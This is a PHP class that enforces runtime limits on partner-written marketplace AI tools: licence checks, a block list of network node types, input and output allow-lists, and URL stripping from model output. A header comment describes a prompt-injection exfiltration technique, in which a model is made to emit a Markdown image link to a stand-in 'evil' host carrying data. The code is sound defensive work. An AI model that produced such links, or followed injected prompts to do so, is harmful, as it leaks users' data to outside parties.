<?php

namespace App\Market;

use App\Models\AiTool;
use App\Models\AiToolRun;
use App\Tools\Definition\ParamSpec;
use App\Tools\Definition\ToolDefinition;
use App\Tools\Runtime\RunContext;
use App\Tools\Runtime\ToolException;
use Illuminate\Support\Facades\Log;
use Throwable;

/**
 * 市场来源 AI 小工具的运行时限制（M3 §8.4 一期）。ToolRunner 只插调用点，逻辑全在这里。
 *
 * 为什么要限制：市场工具的提示词是伙伴写的、客户看不全，提示词注入 / 数据外泄无法 100% 机审（M3 R9），
 * 所以运行时兜底：
 *   1. 授权：运行前查 market 的 tool-license（ToolLicenseGate），再看所属的功能买了没有（ModuleGate）；
 *   2. 禁联网：一期不允许任何会让工具自己访问外部地址的处理方式（当前工具体系里没有这类节点，
 *      这里按名单拦，防止以后加了节点类型却忘了市场工具）；
 *   3. 只喂 reads[]：不在 reads 里的入参在进模型之前就丢掉；
 *   4. 只写 writes[]：不在 writes 里的出参置空（收口器会把它当成「没识别出来」）；
 *   5. 剥 URL：出参、说明、依据里的链接与 Markdown 图片外链一律去掉（典型外泄手法：
 *      让模型输出 ![](https://evil/?q=<数据>)，前端一渲染就把数据带出去了）。
 * 非市场工具全部原样放行，不发任何请求。
 */
final class MarketToolPolicy
{
    /** 会让工具自己联网的处理方式 / 工作流节点类型（一期市场工具一律禁止） */
    public const NETWORK_KINDS = ['http', 'https', 'webhook', 'web', 'web_search', 'websearch', 'search', 'browse', 'browser', 'crawler', 'fetch', 'api', 'plugin', 'mcp', 'tool_call', 'function'];

    /**
     * 运行前：授权 + 禁联网 + 只留 reads 里的入参。
     * 异步运行（$run 已建好）被拒时顺手把运行记录标成失败，否则队列任务吞掉异常后记录会一直挂在「排队中」。
     *
     * @param  array<string, mixed>  $rawInputs
     * @return array<string, mixed>
     *
     * @throws ToolException
     */
    public static function beforeRun(AiTool $tool, ToolDefinition $def, array $rawInputs, RunContext $ctx, ?AiToolRun $run = null): array
    {
        if (! MarketToolMeta::isMarket($tool)) {
            return $rawInputs;
        }
        try {
            if ($ctx->companyId > 0) {
                $license = ToolLicenseGate::assertCanRun($tool, $ctx->companyId);
                ModuleGate::assertOpen($tool, $ctx->companyId, $license);
            }
            $hit = self::networkUse($def->toArray());
            if ($hit !== null) {
                throw new ToolException(\App\Extensions\Wording::of('市场来源的 AI 小工具不能联网')."（{$hit}）", 'MARKET_TOOL_NETWORK_FORBIDDEN', 403);
            }
        } catch (ToolException $e) {
            if ($run !== null) {
                self::markFailed($run, $e);
            }
            throw $e;
        }

        $allowed = self::readKeys($tool, $def);

        return array_intersect_key($rawInputs, array_flip($allowed));
    }

    /**
     * 启用、发布、开一批之前：归某个功能管的工具，功能没开通就不让做。没有这种标记的直接过，一次都不查。
     *
     * @throws ToolException
     */
    public static function assertModuleOpen(AiTool $tool, int $companyId): void
    {
        if (MarketToolMeta::isMarket($tool) && $companyId > 0 && ModuleWire::owned($tool)) {
            ModuleGate::assertOpen($tool, $companyId, ToolLicenseGate::verdict((int) $tool->id, $companyId));
        }
    }

    /**
     * 模型 / 识别跑完、收口之前：只留 writes 里的出参，剥掉所有文本里的链接。
     *
     * @param  array<string, mixed>  $outcome  ToolRunner 里各处理方式返回的结果数组
     * @return array<string, mixed>
     */
    public static function afterRun(AiTool $tool, ToolDefinition $def, array $outcome): array
    {
        if (! MarketToolMeta::isMarket($tool)) {
            return $outcome;
        }
        $writes = array_flip(self::writeKeys($tool, $def));
        $outputs = is_array($outcome['outputs'] ?? null) ? $outcome['outputs'] : [];
        $outcome['outputs'] = self::stripUrls(array_intersect_key($outputs, $writes));
        if (is_array($outcome['confidence'] ?? null)) {
            $outcome['confidence'] = array_intersect_key($outcome['confidence'], $writes);
        }
        if (is_string($outcome['notes'] ?? null)) {
            $outcome['notes'] = self::stripUrls($outcome['notes']);
        }
        if (isset($outcome['evidence'])) {
            $outcome['evidence'] = self::stripUrls($outcome['evidence']);
        }

        return $outcome;
    }

    /**
     * 可读入参：声明了 reads 就取 reads ∩ 工具入参；没声明（或声明里一个参数键都对不上）退回工具声明的全部入参——
     * 入参本身就是工具显式声明、由挂载侧逐个绑定的字段，模型拿不到声明以外的表单数据。
     *
     * @return list<string>
     */
    public static function readKeys(AiTool $tool, ToolDefinition $def): array
    {
        $declared = array_map(static fn (ParamSpec $p): string => $p->key, $def->inputs);
        $reads = MarketToolMeta::keys(MarketToolMeta::get($tool)['reads'] ?? null);
        $hit = array_values(array_intersect($declared, $reads));
        if ($reads !== [] && $hit === []) {
            Log::warning('market.tool.reads_unmatched', ['tool_id' => $tool->id, 'reads' => $reads]);
        }

        return $hit !== [] ? $hit : $declared;
    }

    /** @return list<string> */
    public static function writeKeys(AiTool $tool, ToolDefinition $def): array
    {
        $declared = array_map(static fn (ParamSpec $p): string => $p->key, $def->outputs);
        $writes = MarketToolMeta::keys(MarketToolMeta::get($tool)['writes'] ?? null);
        if ($writes === []) {
            return $declared;
        }

        // 声明了 writes 就严格按它：动态出参（挂载侧临时注入的目标字段）不在声明里也写不进去
        return array_values(array_intersect($declared, $writes));
    }

    /**
     * 定义里有没有联网的处理方式 / 节点。返回命中的说明，没有返回 null。
     * 扫原始数组而不是 ToolDefinition 对象：对象层面不认识的类型在 fromArray 时就被拒了，
     * 这里是给「以后加了联网节点」留的护栏，也用于导入前扫描伙伴提交的原始定义。
     *
     * @param  array<string, mixed>  $raw
     */
    public static function networkUse(array $raw): ?string
    {
        $logic = is_array($raw['logic'] ?? null) ? $raw['logic'] : [];
        $mode = strtolower((string) ($logic['mode'] ?? ''));
        if (in_array($mode, self::NETWORK_KINDS, true)) {
            return "处理方式 {$mode}";
        }
        foreach (['tools', 'functions', 'plugins', 'web_search', 'http', 'webhook', 'endpoint'] as $k) {
            if (! empty($logic[$k])) {
                return "logic.{$k}";
            }
        }
        $nodes = $logic['workflow']['nodes'] ?? [];
        foreach (is_array($nodes) ? $nodes : [] as $n) {
            $type = strtolower((string) (is_array($n) ? ($n['type'] ?? '') : ''));
            if (in_array($type, self::NETWORK_KINDS, true)) {
                return '节点类型 '.$type;
            }
            foreach (['logic', 'config'] as $part) {
                $cfg = is_array($n) && is_array($n[$part] ?? null) ? $n[$part] : [];
                foreach (['tools', 'functions', 'plugins', 'web_search', 'http', 'webhook', 'endpoint'] as $k) {
                    if (! empty($cfg[$k])) {
                        return "节点 {$part}.{$k}";
                    }
                }
            }
        }

        return null;
    }

    /**
     * 递归剥掉字符串里的链接：Markdown 图片整段删掉；Markdown 链接留文字去地址；
     * HTML img / a 标签去掉；裸露的 http(s)/ftp/www./data: 地址替换成空。
     */
    public static function stripUrls(mixed $v): mixed
    {
        if (is_array($v)) {
            foreach ($v as $k => $item) {
                $v[$k] = self::stripUrls($item);
            }

            return $v;
        }
        if (! is_string($v) || $v === '') {
            return $v;
        }
        $s = (string) preg_replace('/!\[[^\]]*\]\([^)]*\)/u', '', $v);
        $s = (string) preg_replace('/!\[[^\]]*\]\[[^\]]*\]/u', '', $s);
        $s = (string) preg_replace('/\[([^\]]*)\]\([^)]*\)/u', '$1', $s);
        $s = (string) preg_replace('/^\s*\[[^\]]+\]:\s*\S+.*$/mu', '', $s);
        $s = (string) preg_replace('/<\s*img\b[^>]*>/iu', '', $s);
        $s = (string) preg_replace('/<\s*a\b[^>]*>(.*?)<\s*\/\s*a\s*>/isu', '$1', $s);
        $s = (string) preg_replace('#\b(?:https?|ftp)://[^\s<>"\'）)\]】，。；]+#iu', '', $s);
        $s = (string) preg_replace('#\bdata:[a-z]+/[a-z0-9.+-]+;base64,[a-z0-9+/=]+#iu', '', $s);
        $s = (string) preg_replace('#(?<![\w@./])www\.[^\s<>"\'）)\]】，。；]+#iu', '', $s);

        return $s === $v ? $v : trim($s);
    }

    private static function markFailed(AiToolRun $run, ToolException $e): void
    {
        try {
            $run->fill([
                'status' => AiToolRun::STATUS_FAILED,
                'error' => mb_substr(\App\Tools\Runtime\ErrorText::show($e), 0, 1000),
                'error_code' => mb_substr($e->errorCode, 0, 32),
            ])->save();
        } catch (Throwable) {
            // 记录失败不影响抛错
        }
    }
}
